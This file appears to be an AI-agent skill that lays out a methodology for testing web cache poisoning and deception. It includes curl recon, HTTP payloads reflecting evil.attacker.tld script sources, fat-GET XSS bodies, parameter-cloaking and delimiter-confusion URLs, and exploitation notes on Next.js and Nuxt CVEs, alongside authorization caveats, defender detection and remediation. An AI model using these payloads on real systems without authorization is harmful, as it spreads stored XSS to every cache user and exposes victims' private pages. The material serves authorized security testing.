---
name: godmode-web-cache-poisoning
description: "Web cache poisoning and web cache deception for authorized testing: identify unkeyed inputs (headers, cookies, query params) with Param Miner, poison shared caches via reflected unkeyed headers (X-Forwarded-Host/Scheme, X-Host), fat-GET and body-in-cache-key gaps, framework internal-cache and data-route bugs (Next.js x-now-route-matches / CVE-2024-46982, Nuxt _payload.json / CVE-2025-27415), parameter cloaking, cache-key normalization/delimiter discrepancies, and internal cache 'entanglement' (resource import, dynamic content). Also covers web cache deception (path/delimiter confusion caching victims' private pages). Load when the target is behind a CDN/cache (Age/X-Cache/CF-Cache-Status headers), when a reflected header could be cached, or when private responses might be cached under an attacker-chosen key. Companion arsenal.md and bypasses.md."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application behind a CDN / shared cache"
severity: high
difficulty: advanced
triggers:
  - "web cache poisoning"
  - "cache poisoning"
  - "web cache deception"
  - "unkeyed header"
  - "param miner"
  - "cache key"
  - "x-forwarded-host poisoning"
  - "fat get"
  - "cache deception"
tags:
  - cache-poisoning
  - cache-deception
  - cdn
  - web
  - unkeyed-input
mitre:
  - T1190
  - T1557
cwe:
  - CWE-444
  - CWE-525
  - CWE-348
owasp:
  - "A05:2021"
  - "A02:2025"
  - "WSTG-INPV-15"
capec:
  - CAPEC-141
  - CAPEC-33
tools:
  - burp-suite
  - param-miner
  - curl
  - nuclei
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-request-smuggling
  - godmode-parameter-pollution
  - godmode-xss
  - godmode-waf-bypass
  - godmode-edge-misconfiguration
  - godmode-nextjs-rsc
authorization: required
sources:
  - title: "PortSwigger — Web cache poisoning (Web Security Academy)"
    url: "https://portswigger.net/web-security/web-cache-poisoning"
    kind: docs
  - title: "PortSwigger Research — Practical Web Cache Poisoning"
    url: "https://portswigger.net/research/practical-web-cache-poisoning"
    date: "2018-08"
    kind: research
  - title: "PortSwigger Research — Web Cache Entanglement: Novel Pathways to Poisoning"
    url: "https://portswigger.net/research/web-cache-entanglement"
    date: "2020-08"
    kind: research
  - title: "PortSwigger Research — Gotta cache 'em all: bending the rules of web cache exploitation"
    url: "https://portswigger.net/research/gotta-cache-em-all"
    date: "2024-08"
    kind: research
  - title: "PortSwigger — Web cache deception"
    url: "https://portswigger.net/web-security/web-cache-deception"
    kind: docs
  - title: "Param Miner (Burp extension / GitHub)"
    url: "https://github.com/PortSwigger/param-miner"
    kind: tool
  - title: "Cached and Confused: Web Cache Deception in the Wild (USENIX Security 2020)"
    url: "https://www.usenix.org/conference/usenixsecurity20/presentation/mirheidari"
    date: "2020"
    kind: research
  - title: "OWASP WSTG v4.2 — WSTG-INPV-15 Testing for HTTP Splitting Smuggling (closest WSTG test; covers cache poisoning via splitting)"
    url: "https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/15-Testing_for_HTTP_Splitting_Smuggling"
    kind: standard
  - title: "Next.js advisory GHSA-gp8f-8m3g-qvj9 — Cache Poisoning (CVE-2024-46982)"
    url: "https://github.com/vercel/next.js/security/advisories/GHSA-gp8f-8m3g-qvj9"
    date: "2024-09-17"
    kind: advisory
  - title: "Rachid Allam (zhero) — Next.js, cache, and chains: the stale elixir"
    url: "https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir"
    date: "2025-01-21"
    kind: research
  - title: "Nuxt advisory GHSA-jvhm-gjrh-3h93 — CDN cache poisoning via /?/_payload.json (CVE-2025-27415)"
    url: "https://github.com/nuxt/nuxt/security/advisories/GHSA-jvhm-gjrh-3h93"
    date: "2025-03-19"
    kind: advisory
  - title: "PortSwigger Research (Zakhar Fedotkin) — Pwned as intended"
    url: "https://portswigger.net/research/pwned-as-intended"
    date: "2026-12-12"
    kind: research
  - title: "PortSwigger Research (James Kettle) — Can AI do novel security research? Meet the HTTP Terminator (range cache poisoning lead)"
    url: "https://portswigger.net/research/can-ai-do-novel-security-research"
    date: "2026-08-05"
    kind: research
---

# Web Cache Poisoning & Deception — Offensive Testing Methodology

A shared cache stores one response and serves it to many users, keyed on part of the request (the "cache key" — usually method + host + path + some query). **Cache poisoning** abuses *unkeyed* inputs: find an input the app reflects into the response but the cache ignores when keying, inject something harmful, and the cache serves your poisoned response to everyone hitting that key. **Cache deception** is the mirror image: trick the cache into storing a *victim's private* response under a key *you* can fetch. Both turn a one-off reflection into a persistent, mass-impact attack — and both come down to a mismatch between what the cache keys on and what the server actually uses.

> **Authorization:** Poisoning a shared cache affects **every real user** of that cache entry — it is inherently high-blast-radius and can persist for the TTL. Only test within a written scope, always use a cache-buster so your probes don't poison real users, target a unique/unused key, and tell the client how to purge. Prefer the safe self-keyed PoCs below. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Confirm a cache** (`Age`, `X-Cache: hit/miss`, `CF-Cache-Status`, `X-Served-By`, `Cache-Control`).
2. **Always add a cache-buster** (unique query param) so every test request has its own key — never poison a live key while probing.
3. **Find unkeyed inputs** with Param Miner (headers, cookies, GET params) — inputs that change the response but not the cache key.
4. **Find a gadget:** does an unkeyed input get reflected/used in a harmful way (XSS, open redirect, bad `<script src>`, DoS)?
5. **Confirm it caches:** poison your buster-keyed entry, then re-request without your probe markers and see the payload served from cache.
6. **For deception:** find a path/delimiter confusion that caches an authenticated page.
7. **Prove impact on a controlled key**, document TTL/purge, recommend keying fixes.

---

## Reconnaissance & Surface Mapping

```bash
# Is there a cache, and does it hit?
curl -sI 'https://target.example/?cb=1' | grep -iE 'age|x-cache|cf-cache-status|x-served-by|cache-control|vary|etag'
# Two identical requests: second shows Age>0 / X-Cache: HIT = cacheable
curl -sI 'https://target.example/?cb=2'; curl -sI 'https://target.example/?cb=2'
```

Note what is in `Vary` (that's keyed) and what isn't. The exploitable surface is everything the server *reads* but the cache *doesn't* key on.

---

## Detection & Triage

### Find unkeyed inputs with Param Miner

Burp → **Param Miner** → *Guess headers* / *Guess cookies* / *Guess GET parameters*. It injects candidate names with a canary value and flags any that change the response. Crucially, enable its **cache-buster** option so testing doesn't poison real users.

```http
GET /?cb=UNIQUE HTTP/1.1
Host: target.example
X-Forwarded-Host: canary1234.evil
X-Forwarded-Scheme: http
X-Host: canary1234.evil
```

```
# Decision tree
Response reflects X-Forwarded-Host (etc.) in a URL/link/script  -> candidate poisoning gadget
Reflected value is unkeyed (changing it doesn't change the key)  -> poisonable
Changing the header changes Vary/key .......................... keyed; not directly poisonable
Adding a body to GET changes the response, not the key ........ fat-GET gadget
Extra param ignored by cache but used by app ................. parameter cloaking gadget
/path/nonexistent.css caches a private page .................. cache DECEPTION
```

### Confirm cacheability (the make-or-break step)

A reflection is only a vuln if it **persists in the cache**. Send the malicious request (with your cache-buster), then request the *same key* clean and confirm the payload is served from cache (`X-Cache: HIT`, `Age>0`). If it doesn't cache, it's a plain reflection, not poisoning.

---

## Exploitation

### Classic: reflected unkeyed header → stored XSS / bad resource

The staple gadget: the app builds an absolute URL from `X-Forwarded-Host` (canonical link, script import, redirect) and the cache doesn't key on it:

```http
GET /en?cb=UNIQUE HTTP/1.1
Host: target.example
X-Forwarded-Host: evil.attacker.tld
```

If the response now contains `<script src="//evil.attacker.tld/x.js">` and that response caches, every visitor to `/en?cb=UNIQUE` loads attacker JS. Other common unkeyed gadgets: `X-Forwarded-Scheme`/`X-Forwarded-Proto` (force an insecure redirect loop or protocol-relative resource), `X-Forwarded-For`, `X-Original-URL`/`X-Rewrite-URL`.

### Fat GET (body in request, not in key)

Some stacks read parameters from a **GET request body** but the cache keys only on the URL:

```http
GET /?param=benign&cb=UNIQUE HTTP/1.1
Host: target.example
Content-Length: 45

param=<script>alert(document.domain)</script>
```

Cache keys on `param=benign`; app uses the body value → poisoned entry under a benign-looking key.

### Parameter cloaking

Hide an extra, harmful parameter behind a delimiter the cache ignores but the app parses (`;` in Rails/Rack, duplicate params). The cache keys on the "clean" URL while the app honours the cloaked parameter:

```http
GET /?utm=1;callback=malicious&cb=UNIQUE HTTP/1.1
Host: target.example
```

Pairs with `godmode-parameter-pollution` for the parser differential.

### Cache-key normalization & delimiter discrepancies (Gotta cache 'em all, 2024)

Servers and caches disagree on which characters are delimiters and how they normalize paths. Exploit that to make the cache key map to one resource while the origin serves another — enabling both poisoning and deception. Probe by sending traversal/delimiter variants and diffing against a baseline:

```text
/path%2f%2e%2e%2fstatic/style.css   # cache sees a static path, origin serves /path
/profile;.css                        # delimiter the origin ignores, cache treats as static
/profile%00.css  /profile#.css       # encoded/null/fragment delimiter confusion
```

### Cache deception (store a victim's private page)

If the cache caches by extension/path pattern (`*.css`, `/static/*`) but the origin ignores the suffix and serves the authenticated page, lure a victim to a crafted URL; the cache stores *their* private response under a key you can then fetch:

```text
https://target.example/account/settings/nonexistent.css
# victim visits (authenticated) -> origin returns their settings page
# cache stores it under .../nonexistent.css -> attacker fetches the same URL, gets victim data
```

### Edge features "working as intended" (2026)

Fedotkin's "Pwned as intended" (PortSwigger, 2026-12-12) looks at CDN and storage features reachable by external clients: S3 `GetObject` response overrides, Wasabi `response-` headers, Envoy internal headers, Akamai Pragma debug headers, EdgeWorkers and NetStorage. The cache-poisoning case: behind Varnish, the response-override query parameters were left out of the cache key, so an override (for example forcing an asset to render inline as `text/html`) could be cached and served for the original asset URL. Test this by adding the storage backend's documented override parameters with a cache-buster and checking whether the overridden response is served for the clean key. Full edge-feature methodology: `godmode-edge-misconfiguration`. The paper's tooling: `github.com/d0ge/bart` (header wordlist, agent skills, uses the Turbo Intruder MCP server) and Bambda checks in `PortSwigger/bambdas`.

### Range-based cache poisoning (research lead, 2026)

Kettle's HTTP Terminator paper (2026-08-05) notes that some servers answer a multi-range `Range` request with `200` instead of `206`, so a cache may store a partial or multipart body as the full object. The paper lists it as a lead, not a proven attack: on an in-scope cached asset with a cache-buster, send `Range: bytes=0-0,1-1` and check whether a `200` comes back and whether the clean key then serves that body.

### Internal cache entanglement (2020)

Beyond the HTTP cache: resource-import caches, fragment caches, and key-normalization gaps inside the app ("entanglement") can be poisoned even when the outer CDN looks safe. Look for dynamically-generated content that is cached with a flawed internal key (e.g. language/locale, A/B flags) and a reflection into it.

---

## Payload Arsenal

Curated unkeyed-input probes and poisoning gadgets. The **full set** — the exhaustive unkeyed header/cookie/param list, every gadget class (reflected-host → script/redirect, DoS via oversized/illegal values, fat-GET bodies), cache-deception path/delimiter suffixes, and framework internal-cache / data-route bugs (Next.js, Nuxt) — is in [`arsenal.md`](arsenal.md). **Always cache-bust (`?cb=UNIQUE`) and prove on a self-created key.**

```http
# Unkeyed-header poisoning probe set (one per request, with a fresh cache-buster):
GET /en?cb=UNIQUE HTTP/1.1
Host: target.example
X-Forwarded-Host: evil.attacker.tld
X-Forwarded-Scheme: http
X-Forwarded-Proto: http
X-Host: evil.attacker.tld
X-Forwarded-Server: evil.attacker.tld
X-Original-URL: /admin
X-Rewrite-URL: /admin
```

```text
# Gadget outcomes to look for in the reflected+cached response:
<script src="//evil.attacker.tld/x.js">   <- reflected X-Forwarded-Host in a resource import  (stored XSS for all)
Location: https://evil.attacker.tld/...    <- redirect poisoning
<link rel=canonical href="//evil...">      <- SEO/redirect gadget
illegal/oversized header value -> 400/500 cached -> cache DoS

# Fat GET (body read by app, cache keys only the URL):
GET /?param=benign&cb=UNIQUE   body: param=<script>alert(document.domain)</script>

# Parameter cloaking (cache ignores the delimiter, app parses it):
GET /?utm=1;callback=malicious&cb=UNIQUE

# Cache deception (origin ignores the suffix, serves the private page; cache stores it):
/account/settings/nonexistent.css       /account/settings;.css       /account/settings%0a.css
/account/settings%2f%2e%2e%2fstatic/x.js

# Confirm it CACHES (the make-or-break step):
#   request the SAME key clean -> payload served with  X-Cache: HIT  /  Age>0
```

---

## Current Techniques & Recent CVEs

| Date | Technique / research | Applies to | Notes / Source |
|---|---|---|---|
| 2024-08 | **Cache-key path/delimiter confusion & normalization** (poisoning + deception) | origin vs cache parser disagreements | "Gotta cache 'em all" — probe with traversal/delimiter diffing (PortSwigger) |
| 2020-08 | **Web cache entanglement** — internal/resource-import caches, key normalization | apps with secondary caches, dynamic content | Param Miner itself can miss unkeyed headers in some cases (PortSwigger) |
| 2020 | **Web cache deception in the wild** — path confusion caches private pages | sites keying on extension/path pattern | USENIX "Cached and Confused" measurement study |
| 2018-08 | **Practical cache poisoning** — unkeyed headers (`X-Forwarded-Host`, etc.), fat GET, cloaking | reverse-proxy/CDN caches | the foundational methodology (PortSwigger) |
| 2026-12 | **Edge features as intended** — storage response-override parameters left out of the Varnish cache key; S3/Wasabi/Envoy/Akamai debug and EdgeWorkers exposure | CDNs and object-storage origins | Fedotkin, "Pwned as intended" (PortSwigger); see `godmode-edge-misconfiguration` |
| 2026-08 | **Range cache poisoning (lead)** — multi-range request answered `200` not `206` may be cached as the full object | caches in front of range-capable origins | Kettle, HTTP Terminator paper (PortSwigger) |
| 2024-09 | **CVE-2024-46982** — Next.js Pages Router: the request header `x-now-route-matches` makes a non-dynamic `getServerSideProps` route pass the internal SSG check, so Next.js caches per-request data and sends `Cache-Control: s-maxage=1, stale-while-revalidate` (which upstream CDNs may also cache). Adding `__nextDataReq` caches the JSON `pageProps` for the HTML route (DoS); a value reflected by `getServerSideProps` (user-agent, locale, etc.) is served as `text/html` to later visitors (stored XSS) | Next.js >= 13.5.1 < 13.5.7, >= 14.0.0 < 14.2.10; Pages Router only, non-dynamic SSR routes (`pages/dashboard.tsx`, not `pages/blog/[slug].tsx`); App Router and Vercel-hosted apps not affected | GHSA-gp8f-8m3g-qvj9 (CVSS 7.5, no workaround); zhero, "the stale elixir" (2025-01-21), which notes the `__nextDataReq` part was not covered by the fix |
| 2025-03 | **CVE-2025-27415** — Nuxt: `/?/_payload.json` renders the page payload as JSON; a CDN that ignores the query string when caching serves that JSON to later visitors (DoS) | Nuxt >= 3.0.0 < 3.16.0 behind a query-ignoring CDN | GHSA-jvhm-gjrh-3h93 |

Cache poisoning/deception is a methodology; product-specific instances get CVEs — verify any CVE/version against the vendor advisory before citing. The 2024–2025 framework CVEs (Next.js, Nuxt) show the modern twist: **SSR/CDN caches keyed loosely around framework-specific headers/props** — look for internal-cache headers (`x-now-route-matches`), data-route switches (`__nextDataReq`, `/_payload.json`) and RSC-payload handling gaps on meta-framework targets. Next.js and RSC specifics: `godmode-nextjs-rsc`.

## Bypass Playbook

Caches sit alongside WAFs; a poisoned entry serves past the WAF to every user (the malicious response is already stored). The **full cache-key discrepancy tree** — every way the cache key and the origin's effective input diverge (unkeyed headers, fat GET, cloaking, path/delimiter/normalization, Vary gaps, suffix/extension keying), each tied to the CDN behavior it exploits — is in [`bypasses.md`](bypasses.md).

```text
# The unifying primitive: find input the ORIGIN uses but the CACHE KEY ignores (or vice versa).
unkeyed header reflected        X-Forwarded-Host/Scheme/Proto, X-Host, X-Original-URL
body on a GET (fat GET)         cache keys the URL, app reads the body
cloaked parameter               ?utm=1;evil=payload   (cache ignores ';', app parses)
path/delimiter normalization    /x%2f%2e%2e%2fstatic/  cache sees static, origin serves /x
suffix/extension keying         /private/page.css     cache stores by *.css, origin ignores suffix
Vary omission                   response varies on a header the cache doesn't key
```

Delimiter/normalization confusion overlaps with `godmode-request-smuggling` (a desync can inject a poisoned response straight into the cache) and `godmode-parameter-pollution` (cloaking). Use `godmode-waf-bypass` if the reflection payload itself is filtered before it reaches the cacheable response.

## Proving Impact (Safe PoC)

- **Always cache-bust and self-key.** Prove the vuln on a **unique key you created** (your `cb=` value), not a real page real users hit. Show: (1) your request injects the payload, (2) a clean request to the *same key* returns it from cache (`X-Cache: HIT`).
- Use a **benign marker** — `<script>alert(document.domain)</script>` pointing at a sink you control, or a harmless redirect to a benign host — never malware or a credential harvester.
- For deception, prove it with **your own second account**: visit the crafted URL as account A, fetch it unauthenticated/as account B, show A's data returned. Don't harvest real users.
- Document the **TTL and how to purge** the poisoned entry, and purge it (or have the client purge) immediately after proving.

## Detection / Defender View

- **In logs:** requests carrying unusual `X-Forwarded-*`/`X-Host`/`X-Original-URL` headers that get reflected; GET requests with bodies (fat GET); odd delimiters/encoded traversal in paths; cache entries whose content doesn't match their key; spikes of identical responses served from cache containing external script/redirect targets.
- **Telemetry/queries:** alert when a cached response references an unexpected external host; when private/authenticated content is served with a cacheable status; on `Cache-Control` misconfig (public on authenticated responses); monitor for `Age>0` on responses that should be `no-store`.
- **Hunt:** user reports of unexpected redirects/scripts site-wide (classic poisoning symptom); CDN entries for `*.css`/`*.js` keys returning HTML/account pages (deception); sudden identical content across many users.

## Remediation

- **Key on every input the server actually uses** — if the app reads `X-Forwarded-Host`, either key on it or (better) don't trust it; add relevant headers to `Vary` or strip them at the edge.
- **Don't reflect untrusted headers** into responses (canonical links, scripts, redirects); build absolute URLs from server config, not request headers.
- **Never cache authenticated/private responses:** send `Cache-Control: no-store, private` for anything user-specific; decide cacheability by content, not just extension/path.
- **Normalize consistently** between cache and origin: agree on delimiters, path normalization, and parameter parsing (closes "Gotta cache 'em all" and cloaking gaps).
- **Don't let the cache key on a stripped suffix** (`.css` on a dynamic page) — the origin must honour the same path the cache keyed on, or return `no-store` for mismatches.
- **Excluded/cloaked parameters:** ensure the cache and app parse the same parameter set; reject unexpected delimiters.

## Engagement Cheatsheet

```bash
# 1. confirm cache + always cache-bust
curl -sI 'https://target.example/?cb=rand' | grep -iE 'age|x-cache|cf-cache-status|vary'
# 2. Param Miner (Burp): Guess headers/cookies/params WITH cache-buster enabled
# 3. gadget: X-Forwarded-Host -> reflected into <script src>/redirect ? then confirm it CACHES
# 4. fat GET / parameter cloaking / delimiter confusion for stubborn caches
# 5. deception: /private/page/x.css -> does cache store the authenticated page?
# 6. prove on a self-created key with a benign marker; record TTL + purge; "key on used inputs / no-store private"
```

## Pitfalls & OPSEC

- **Blast radius is everyone.** Forgetting the cache-buster while probing can poison real traffic — Param Miner's cache-buster exists for exactly this; keep it on.
- A reflection that **doesn't cache is not poisoning** — always prove the `X-Cache: HIT` persistence step.
- Cache keys can include things you can't see (internal normalization, `Vary`, device class) — a payload that works for you may not reach other users; confirm the key.
- **TTL matters:** short TTL = transient impact; note it honestly. Long TTL + no purge = report as critical and purge promptly.
- CDNs differ wildly (Cloudflare vs Fastly vs Akamai vs Varnish) — behaviour and keyed inputs vary; fingerprint first.
- Deception requires an authenticated victim request to the crafted URL — don't fabricate impact; demonstrate with your own accounts.
- Some "poisoning" is just a self-cached response only you receive — verify cross-user reach conceptually before claiming mass impact.

## Key References

- CWE-444 (interpretation inconsistency), CWE-525 (sensitive info in cache), CWE-348 (use of less trusted source); OWASP A05:2021 / A02:2025; WSTG-INPV-15 (v4.2; the WSTG has no dedicated cache-poisoning test); CAPEC-141, CAPEC-33; ATT&CK T1190, T1557.
- PortSwigger — Web cache poisoning (Academy) — https://portswigger.net/web-security/web-cache-poisoning
- PortSwigger Research — Practical Web Cache Poisoning (2018) — https://portswigger.net/research/practical-web-cache-poisoning
- PortSwigger Research — Web Cache Entanglement (2020) — https://portswigger.net/research/web-cache-entanglement
- PortSwigger Research — Gotta cache 'em all (2024) — https://portswigger.net/research/gotta-cache-em-all
- PortSwigger — Web cache deception — https://portswigger.net/web-security/web-cache-deception
- Param Miner — https://github.com/PortSwigger/param-miner
- USENIX — Cached and Confused: Web Cache Deception in the Wild (2020) — https://www.usenix.org/conference/usenixsecurity20/presentation/mirheidari
- Next.js GHSA-gp8f-8m3g-qvj9 / CVE-2024-46982 (2024-09-17) — https://github.com/vercel/next.js/security/advisories/GHSA-gp8f-8m3g-qvj9
- zhero — Next.js, cache, and chains: the stale elixir (2025-01-21) — https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir
- Nuxt GHSA-jvhm-gjrh-3h93 / CVE-2025-27415 (2025-03-19) — https://github.com/nuxt/nuxt/security/advisories/GHSA-jvhm-gjrh-3h93
- PortSwigger Research — Pwned as intended (2026-12-12) — https://portswigger.net/research/pwned-as-intended
- PortSwigger Research — Meet the HTTP Terminator (2026-08-05) — https://portswigger.net/research/can-ai-do-novel-security-research
